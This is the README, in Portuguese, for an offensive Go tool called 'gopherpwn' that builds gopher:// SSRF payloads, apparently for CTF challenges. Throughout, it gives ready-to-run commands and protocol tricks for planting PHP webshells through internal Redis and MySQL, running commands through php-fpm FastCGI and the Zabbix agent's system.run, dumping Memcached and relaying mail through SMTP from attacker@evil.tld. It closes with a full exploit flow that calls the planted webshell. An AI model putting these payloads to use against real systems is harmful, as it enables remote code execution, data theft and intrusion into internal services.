# gopherpwn — payloads gopher:// para protocol smuggling via SSRF

Gera a URL `gopher://` que transforma uma SSRF "burra" (`curl <url>`, `file_get_contents`,
`Net::HTTP`, qualquer coisa que aceite `gopher://`) em **RCE ou leitura de serviço interno**.
O curl abre um socket TCP para o host:porta do gopher e despeja bytes crus — então, com os
bytes certos, você fala MySQL, Redis, FastCGI, Zabbix ou Memcached com um serviço que só
escuta em `127.0.0.1`.

É o `gopherus` reescrito em Go: binário estático, zero dependências, e emite NDJSON
(`-json`) para o `ctfmotor`. Nasceu resolvendo desafios de CTF de SSRF -
Protocol Smuggling MySQL/Redis/FastCGI/Zabbix/Memcached/SMTP.

## Uso

```bash
gopherpwn <mysql|redis|fastcgi|zabbix|memcached|smtp> [opções]
```

O resultado é uma linha: a URL `gopher://` pronta. Por padrão ela é **URL-encodada duas
vezes** — uma para o próprio gopher e outra porque ela ainda vai dentro de um parâmetro
HTTP (`?url=...`). Se o alvo decoda o valor **uma vez** antes de repassar ao curl (o caso
mais comum: PHP `$_GET`), use **`-single-encode`**.

### A regra do `-single-encode`

| Como a SSRF recebe o alvo | flag |
|---|---|
| `curl "$_GET['u']"` (PHP decoda 1x o query antes) | `-single-encode` |
| você cola a URL crua direto no cliente / campo já decodificado | `-single-encode` |
| a URL entra num JSON/param que **não** é URL-decodado | padrão (encode duplo) |

Na dúvida: rode com `-single-encode`, mande via `curl --data-urlencode`, e confira no
`oobcatch`/captura se os bytes chegaram certos. Foi assim que todos os desafios 30–34 caíram.

## Protocolos

### mysql (porta 3306)
Monta `HandshakeResponse41` (seq 1) + `COM_QUERY` (seq 0) num só fluxo. **Só funciona com
`skip-grant-tables` ou senha vazia** — a autenticação com scramble exige ler o greeting do
servidor, o que o gopher (mão única) não consegue.

```bash
# webshell via INTO OUTFILE (precisa FILE priv + secure_file_priv vazio)
gopherpwn mysql -outfile /var/www/html/sh.php -single-encode
gopherpwn mysql -query "SELECT ... INTO OUTFILE '/tmp/x'" -user root -single-encode
```

### redis (porta 6379)
Serializa comandos em **RESP multibulk** (não inline: inline quebra em aspas/newline). Sempre
fecha com `QUIT` — sem isso o `curl gopher://` do servidor fica pendurado esperando resposta
e a SSRF estoura o timeout.

```bash
# webshell: CONFIG SET dir/dbfilename no docroot + SET + SAVE
gopherpwn redis -outfile /var/www/html/sh.php -single-encode
gopherpwn redis -cmds 'config get dir;info server' -single-encode
```
O `;` separa comandos **fora de aspas** (o `;` do `<?php ...; ?>` fica intacto). Dentro de
`"..."` valem `\n \r \t`. Lembre: o Redis grava o RDB com o umask dele — se o arquivo sair
`0600 redis:redis`, o php-fpm devolve 403 até algo (um cron `chmod o+r`, p.ex.) liberar.

### fastcgi (porta 9000)
`FCGI_BEGIN_REQUEST` + `PARAMS` (com `PHP_VALUE: auto_prepend_file=php://input` e
`allow_url_include=On`) + `STDIN` com `<?php system('cmd')?>`. Executa direto no php-fpm, sem
gravar arquivo. O `SCRIPT_FILENAME` precisa ser um `.php` que **exista**.

```bash
gopherpwn fastcgi -fcgi-cmd 'id' -fcgi-file /var/www/html/index.php -single-encode
```

### zabbix (porta 10050)
Requisição do agente Zabbix: `ZBXD\x01` + datalen(8, LE) + `system.run[<cmd>]`. Precisa de
`AllowKey=system.run[*]` no `zabbix_agentd.conf` e a origem tem de bater com `Server=` (por
isso a SSRF de localhost passa e a conexão direta é recusada).

```bash
gopherpwn zabbix -query 'system.run[id]' -single-encode
```

**Detalhe que custou caro (desafio 11):** o curl termina o seletor gopher com um `\r\n` que
não dá para suprimir; esses 2 bytes entram no corpo. Por isso o datalen é `len(chave)+2` — se
fosse `len(chave)`, o agente 5.0 loga *"Message is longer than expected N bytes. Message
ignored."* e descarta em silêncio (chaves sem parâmetro às vezes passavam por corrida de
segmento TCP; com parâmetro, nunca).

### memcached (porta 11211)
Protocolo texto. Cada `-cmds` (separado por `;`) vira uma linha CRLF; `\r\n`/`\n` literais
dentro do comando são convertidos (para o valor de um `set`). Fecha com `quit`.

```bash
gopherpwn memcached -cmds 'stats items;stats cachedump 3 100;get users' -single-encode
```

### smtp (porta 25)
Fala com um SMTP interno: `MAIL FROM` / `RCPT TO` / `DATA` num só fluxo (útil para
disparar e-mail interno ou abusar de relay através de um SSRF).

```bash
gopherpwn smtp -smtp-from 'attacker@evil.tld' -smtp-to 'victim@internal' \
          -smtp-data $'Subject: oi\r\n\r\ncorpo' -single-encode
```

## Opções comuns

| flag | efeito |
|---|---|
| `-host`, `-port` | serviço interno alvo (padrão `127.0.0.1` e a porta do protocolo) |
| `-outfile` | atalho de webshell PHP (mysql/redis) |
| `-shell-var` | nome do parâmetro GET da webshell (padrão `c`) |
| `-single-encode` | URL-encoda só uma vez (ver tabela acima) |
| `-raw` | imprime os bytes crus em hex (para depurar/capturar) |
| `-smtp-from` / `-smtp-to` / `-smtp-data` | campos do fluxo SMTP (protocolo `smtp`) |
| `-json` | NDJSON (contrato `../EVENTOS.md`): evento `payload` |

## Fluxo típico

```bash
# 1) achar o serviço interno (via a própria SSRF ou file:// lendo /proc/net/tcp)
# 2) gerar o payload
P=$(gopherpwn redis -outfile /var/www/html/sh.php -single-encode)
# 3) disparar pela SSRF
curl -s "http://alvo/?url=$P" --data-urlencode ...   # conforme o alvo
# 4) usar a webshell / ler a resposta
curl "http://alvo/sh.php?c=id"
```

## Build

```bash
cd programas/gopherpwn && go build -o gopherpwn .
# ou pelo programas/build.sh (com as demais)
```
